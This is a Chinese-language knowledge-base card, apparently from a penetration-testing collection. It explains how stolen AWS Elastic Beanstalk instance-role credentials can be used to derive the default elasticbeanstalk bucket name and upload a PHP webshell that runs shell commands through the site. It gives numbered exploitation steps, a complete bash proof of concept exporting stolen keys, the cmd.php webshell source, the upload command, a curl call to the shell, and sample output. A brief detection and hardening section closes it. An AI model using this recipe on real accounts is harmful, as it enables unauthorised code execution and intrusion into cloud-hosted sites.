---
id: cloud-cloud-iam-elasticbeanstalk-role-s3-bucket-webshell-rce
title: Elastic Beanstalk 实例角色凭据的默认 S3 权限：AWSElasticBeanstalkWebTier 允许写 elasticbeanstalk-<region>-<account-id> 桶，上传 cmd.php 到应用源桶 getshell
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: elasticbeanstalk-instance-role-s3-bucket-webshell-upload-rce
tags:
- cloud
- aws
- iam
- s3
- elasticbeanstalk
- webshell
- rce
- credentials
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1348
  verified_at: '2026-12-17T06:35:26+08:00'
  notes: 已对照原文全文与图片06/07/08/11/13/14/15/16/17/18核对：IMDS 目录、iam/security-credentials/aws-elasticbeanstalk-ec2-role 凭证 JSON、instance-identity document（accountId/region us-east-1，img08）、aws ssm send-command AccessDenied（img11）、aws s3 ls AccessDenied（img13）、aws s3 ls s3://elasticbeanstalk-us-east-1-<account>/ --recursive（img14）、cmd.php 代码（img15）、aws s3 cp 命令与上传回显（img16/17，原文中文正文把回显写成 s3://docs.redact.com/cmd.php 但截图实为 s3://elasticbeanstalk-us-east-1-7.../cmd.php，卡片按截图正确）、https://docs.redact.com/cmd.php?cmd=ls+-al+%2F 目录回显（img18）均一致；AWSElasticBeanstalkWebTier 仅允许 elasticbeanstalk 前缀桶与原文一致（原文“elasticbeanstack”为笔误）。原文无 CVE、未写受影响版本，未设 affected_versions 正确。dedup 候选中仅 cloud-s3-unauth-endpoint-php-upload-rce 共享 S3 写→PHP RCE 末端，但该卡为 LocalStack 无鉴权匿名上传，本卡为真实 AWS+EB 实例角色凭据+按策略拼桶名，环境/触发/PoC 不同，其余候选 sink 各异，dedup_review 成立；dup-scan.json 未涉及本卡。skipped 的 asset 代理 SSRF→IMDSv1 草稿与 cloud-metadata-ssrf-imdsv1-iam-credential 同 sink，reject 成立。domain=cloud 与 path cloud/cloud-iam 首段一致，无 CTF/比赛名、无 sources/source_url。
url: /docs/cloud/cloud-iam/cloud-cloud-iam-elasticbeanstalk-role-s3-bucket-webshell-rce/
draft: false
kb_aliases:
- Elastic Beanstalk RCE
- elasticbeanstalk S3 桶 getshell
- AWSElasticBeanstalkWebTier
- aws s3 cp webshell
- elasticbeanstalk-us-east-1 桶
- 实例角色 S3 桶上传 webshell
---

## 一句话结论

拿到 AWS Elastic Beanstalk 实例角色 `aws-elasticbeanstalk-ec2-role` 的临时凭据后，按默认托管策略 `AWSElasticBeanstalkWebTier` 的授权，该角色可对名字以 `elasticbeanstalk` 开头的 S3 桶读写；用 instance-identity 文档的 `region` + `accountId` 拼出桶名 `elasticbeanstalk-<region>-<account-id>`，`aws s3 ls --recursive` 列举后 `aws s3 cp cmd.php s3://<桶>/` 上传，再访问站点域名下的 `/cmd.php?cmd=<命令>` 即在站点服务器上执行命令（原文实测 `cmd=ls -al /` 回显目录）。

## 原理

- **桶名规则**：Elastic Beanstalk 为每个环境创建 S3 桶，命名 `elasticbeanstalk-<region>-<account-id>`（`accountId`、`region` 来自 EC2 元数据的 `/latest/dynamic/instance-identity/document/`，如 us-east-1）。
- **默认策略允许写 elasticbeanstalk-* 桶**：`aws-elasticbeanstalk-ec2-role` 挂 AWS 托管策略 `AWSElasticBeanstalkWebTier`，原文查文档确认该策略只允许访问以 `elasticbeanstalk` 开头的 S3 桶：`aws s3 ls`（ListBuckets）被 AccessDenied，但 `aws s3 ls s3://elasticbeanstalk-us-east-1-<account>/ --recursive` 成功 → 存在该角色的 S3 列举/读写权限（按桶名前缀限定）。
- **桶对象经站点解析执行**：上传到该桶根的对象可经站点域名 `docs.redact.com` 访问并作为 PHP 解析——原文 `aws s3 cp cmd.php s3://.../` 后，请求 `https://docs.redact.com/cmd.php?cmd=ls+-al+%2F` 返回 Linux 目录列表（图 17/18）。
- **失败方向**（原文先试过）：`aws ssm send-command` → AccessDenied（无 ssm:SendCommand）；SSH → 22 端口关闭（SSRF 打 `169.254.169.254:22` 得 CloudFront 504）；`aws s3 ls` 列所有桶 → AccessDenied。最终靠“桶名前缀规则 + instance-identity 文档”拼出确定桶名成功。

## 触发条件

- 攻击者持有 Elastic Beanstalk 实例角色（`aws-elasticbeanstalk-ec2-role`）的有效临时凭据（如经 SSRF 读 IMDS 获取）。
- 该角色带默认 Elastic Beanstalk 托管策略（如 AWSElasticBeanstalkWebTier），对 `elasticbeanstalk-*` 桶有读写权限。
- 桶名可按 `elasticbeanstalk-<region>-<account-id>` 推出；环境/站点会从该桶提供对象并被 PHP 等脚本引擎解析（原文站点域名可直接访问桶内对象）。
- 临时凭据可在 AWS 外部使用（有效期内的 STS 会话凭证）。

## 利用步骤

1. 用盗取的凭据：`export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=... AWS_SESSION_TOKEN=... AWS_DEFAULT_REGION=us-east-1`；`aws sts get-caller-identity` 看到 `assumed-role/aws-elasticbeanstalk-ec2-role/i-...`。
2. 试错：`aws ssm send-command`（AccessDenied）、SSH（端口关）、`aws s3 ls`（AccessDenied，无 ListBuckets）。
3. 读 `/latest/dynamic/instance-identity/document/` 得 `accountId`、`region` → 拼桶名 `elasticbeanstalk-us-east-1-<accountId>`。
4. `aws s3 ls s3://elasticbeanstalk-us-east-1-<accountId>/ --recursive` 列举对象（应用版本、.war 等）。
5. 写 `cmd.php`（`<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; system($_REQUEST['cmd']); echo "</pre>"; die; }?>`），`aws s3 cp cmd.php s3://elasticbeanstalk-us-east-1-<accountId>/`。
6. 访问 `https://<站点域名>/cmd.php?cmd=ls+-al+%2F` → 命令回显，RCE。

## PoC

```bash
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
export AWS_DEFAULT_REGION=us-east-1
aws sts get-caller-identity

aws s3 ls s3://elasticbeanstalk-us-east-1-<accountId>/ --recursive

cat > cmd.php <<'EOF'
<?php if(isset($_REQUEST['cmd'])){ echo "<pre>"; $cmd=($_REQUEST['cmd']); system($cmd); echo "</pre>"; die; }?>
EOF
aws s3 cp cmd.php s3://elasticbeanstalk-us-east-1-<accountId>/
curl 'https://docs.redact.com/cmd.php?cmd=ls+-al+%2F'
```

```text
# 原文截图实测
upload: ./cmd.php to s3://elasticbeanstalk-us-east-1-<accountId-部分打码>/cmd.php
GET https://docs.redact.com/cmd.php?cmd=ls+-al+%2F
-> total 120 ... drwxr-xr-x ... （目录列表）
```

## 变体与关联

- 前置卡：[[cloud-metadata-asset-proxy-ssrf-imdsv1-elasticbeanstalk-role-credentials]]（SSRF→IMDSv1 获取本卡所需凭据）、[[cloud-metadata-ssrf-imdsv1-iam-credential]]（SSRF→IMDS 通用卡）。
- 关联：[[cloud-s3-unauth-endpoint-php-upload-rce]]（S3 端点无鉴权上传 PHP，无凭据场景）、[[cloud-cloud-iam-s3-bucket-name-brute-source-ssm-lambda]]（按桶名规律爆破 S3）、[[cloud-s3-write-acp-acl-takeover]]。
- 变体：其他 Elastic Beanstalk 环境角色/托管策略同理；若桶是静态站托管，上传 HTML/JS 可做存储型 XSS 或投毒前端。
- 边界：角色 S3 权限被收紧、桶名不按默认规则、桶与站点无映射或对象不在可执行上下文时，上传不构成 RCE。原文未展开桶对象被站点域名 PHP 解析的具体映射（仅截图实证）。

## 检测与防御

- 防御：收紧 Elastic Beanstalk 实例角色 S3 权限（限定具体桶/只读）；部署权限与实例角色分离；桶内对象不做脚本解析；启用 IMDSv2。
- 检测：CloudTrail 中 `assumed-role/aws-elasticbeanstalk-ec2-role` 的 `s3:ListBucket`、`s3:PutObject`（尤其 .php/.jsp 等扩展名）异常调用；站点突然出现 webshell；桶对象变更告警。
